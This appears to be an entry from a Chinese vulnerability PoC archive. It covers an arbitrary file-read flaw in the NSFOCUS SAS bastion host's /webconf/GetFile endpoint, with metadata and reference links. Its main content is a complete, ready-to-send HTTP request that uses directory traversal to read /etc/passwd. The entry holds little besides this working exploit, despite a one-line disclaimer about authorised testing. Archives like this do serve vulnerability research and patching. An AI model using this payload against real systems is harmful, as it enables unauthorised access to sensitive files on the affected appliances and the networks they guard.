---
title: 绿盟SAS堡垒机 /webconf/GetFile 任意文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: 绿盟
product: 绿盟SAS
published: '2023-08-11'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/e98f2529-e391-4d22-a754-1f6403c38ad0
biupoc_url: https://poc.biu.life/ti/vcEWO3zQRroC9DNDmJgvDm7f1kHTgbKAGvxe2qFo-3hLoKMItaLNGh6-wePBH9owaHyHNBjNp2LrUmpwwgf_0iCg0Lj5NCXqzSOyvsLA67MY6i6zlhOm
references:
- https://github.com/ibaiw/2023Hvv/blob/main/%E7%BB%BF%E7%9B%9Fsas%E5%AE%89%E5%85%A8%E5%AE%A1%E8%AE%A1%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://bbs.decoyit.com/thread-591-1-1.html
- https://peiqi.wgpsec.org/wiki/webapp/%E7%BB%BF%E7%9B%9F/%E7%BB%BF%E7%9B%9F%20SAS%E5%A0%A1%E5%9E%92%E6%9C%BA%20GetFile%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://www.nsfocus.com.cn/html/2023/592_0811/72.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E7%BB%BF%E7%9B%9F-SAS%E5%A0%A1%E5%9E%92%E6%9C%BA-GetFile-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2023-4618.html
- https://avd.aliyun.com/detail?id=AVD-2023-1678143
- https://zhuanlan.zhihu.com/p/650306528
- https://stack.chaitin.com/techblog/detail/180
- https://www.aqtd.com/nd.jsp?id=4743
---

# 绿盟SAS堡垒机 /webconf/GetFile 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vcEWO3zQRroC9DNDmJgvDm7f1kHTgbKAGvxe2qFo-3hLoKMItaLNGh6-wePBH9owaHyHNBjNp2LrUmpwwgf_0iCg0Lj5NCXqzSOyvsLA67MY6i6zlhOm) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：绿盟SAS
- **收录日期**：2023-08-11
- **PoC 状态**：Public

## 描述

绿盟SAS堡垒机 GetFile 任意文件读取漏洞

## PoC

```http
GET /webconf/GetFile/index?path=../../../../../../../../../../../../../../etc/passwd HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Connection: keep-alive
Cookie: PHPSESSID=4d44c08bdf4492b7877f79ffa7122d3c
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: none
Sec-Fetch-User: ?1
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:109.0) Gecko/20100101 Firefox/116.0
```

独立文件：[`pocs/2023/2023_绿盟sas堡垒机-webconf-getfile-任意文件读取漏洞.http`](../../pocs/2023/2023_绿盟sas堡垒机-webconf-getfile-任意文件读取漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/e98f2529-e391-4d22-a754-1f6403c38ad0
- https://github.com/ibaiw/2023Hvv/blob/main/%E7%BB%BF%E7%9B%9Fsas%E5%AE%89%E5%85%A8%E5%AE%A1%E8%AE%A1%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://bbs.decoyit.com/thread-591-1-1.html
- https://peiqi.wgpsec.org/wiki/webapp/%E7%BB%BF%E7%9B%9F/%E7%BB%BF%E7%9B%9F%20SAS%E5%A0%A1%E5%9E%92%E6%9C%BA%20GetFile%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://www.nsfocus.com.cn/html/2023/592_0811/72.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E7%BB%BF%E7%9B%9F-SAS%E5%A0%A1%E5%9E%92%E6%9C%BA-GetFile-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2023-4618.html
- https://avd.aliyun.com/detail?id=AVD-2023-1678143
- https://zhuanlan.zhihu.com/p/650306528
- https://stack.chaitin.com/techblog/detail/180
- https://www.aqtd.com/nd.jsp?id=4743
